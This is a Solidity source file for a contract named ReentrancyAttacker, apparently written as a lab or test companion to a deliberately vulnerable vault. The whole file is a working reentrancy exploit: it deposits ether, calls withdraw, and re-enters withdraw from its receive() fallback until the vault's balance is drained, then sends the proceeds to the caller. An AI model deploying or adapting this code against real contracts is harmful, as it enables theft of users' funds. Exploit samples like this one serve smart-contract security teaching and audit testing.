// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVulnerableVault {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
}

/**
 * @title ReentrancyAttacker
 * @dev Malicious contract that exploits reentrancy in VulnerableVault
 * Falls back to re-enter withdraw() multiple times in a single transaction.
 */
contract ReentrancyAttacker {
    IVulnerableVault public target;
    uint256 public attackAmount;
    bool public attackInProgress;

    constructor(address _target) {
        target = IVulnerableVault(_target);
    }

    function attack(uint256 _amount) external payable {
        require(msg.value >= _amount, "Insufficient ETH for deposit");
        attackAmount = _amount;
        attackInProgress = true;
        
        target.deposit{value: _amount}();
        target.withdraw(_amount);
        
        attackInProgress = false;
    }

    // Fallback receives ETH and re-enters withdraw()
    receive() external payable {
        if (attackInProgress && address(target).balance >= attackAmount) {
            target.withdraw(attackAmount);
        }
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }

    function withdraw() external {
        payable(msg.sender).transfer(address(this).balance);
    }
}